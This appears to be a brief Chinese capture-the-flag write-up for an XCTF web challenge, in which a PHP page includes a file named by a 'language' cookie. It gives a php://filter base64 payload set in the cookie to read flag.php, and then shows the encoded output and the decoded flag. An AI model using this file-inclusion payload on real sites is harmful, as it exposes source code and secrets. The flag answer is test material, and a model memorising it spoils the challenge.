https://adworld.xctf.org.cn/challenges/details?hash=4c0925be-17ac-11ed-9827-fa163e4fa633&task_category_id=3

界面如下：
 
查看源代码：
 
![image](https://user-images.githubusercontent.com/24793807/196469087-c8c4cd7e-e1e5-4920-9d01-4d66bda24dbe.png)

从cookie中读取language，if条件中，若$lan不存在则包含english.php，存在则将$lan拼接.php进行包含

`**Payload: php://filter/read=convert.base64-encode/resource=flag**`

_// php://协议的filter读取源码，read=指定base64转换过滤器，flag进行base64编码_

设置cookie: language=php://filter/read=convert.base64-encode/resource=flag

得到base64加密的flag如下
PD9waHANCiRmbGFnPSJjeWJlcnBlYWNlezVlNTZlYjQzOWU5ZGUzNTVkMTA4ZmNkNDg2YjIwNTk0fSI7DQo/Pg==

解码得flag=cyberpeace{5e56eb439e9de355d108fcd486b20594}